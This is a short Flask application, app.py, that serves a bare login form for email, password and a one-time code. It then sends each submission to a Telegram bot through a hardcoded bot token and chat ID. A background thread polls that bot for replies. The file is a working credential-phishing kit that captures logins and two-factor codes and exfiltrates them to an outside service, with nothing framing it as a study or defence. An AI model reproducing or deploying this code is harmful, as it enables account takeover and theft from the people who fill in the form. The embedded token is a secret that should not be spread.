# app.py
from flask import Flask, request, render_template_string
import requests
import time
import threading

app = Flask(name)
BOT_TOKEN = "8915027706:AAHFAe66mvcmsztoRDMMgy5lfOoj-s2Ekf8"
CHAT_ID = "7834157804"

HTML = '''
<form action="/login" method="post">
  Email: <input name="email"><br>
  Password: <input name="pass" type="password"><br>
  Code: <input name="code"><br>
  <input type="submit">
</form>
'''

@app.route('/')
def index():
    return render_template_string(HTML)

@app.route('/login', methods=['POST'])
def login():
    email = request.form['email']
    pwd = request.form['pass']
    code = request.form['code']
    msg = f"Email: {email}\nPass: {pwd}\nCode: {code}"
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
                  json={"chat_id": CHAT_ID, "text": msg})
    return "Login attempt recorded. Refresh for updates."

def refresh_loop():
    offset = 0
    while True:
        resp = requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates",
                            params={"offset": offset, "timeout": 5})
        for update in resp.json().get("result", []):
            print("New update:", update["message"]["text"])
            offset = update["update_id"] + 1
        time.sleep(5)

threading.Thread(target=refresh_loop, daemon=True).start()

if name == 'main':
    app.run(host='0.0.0.0', port=80)
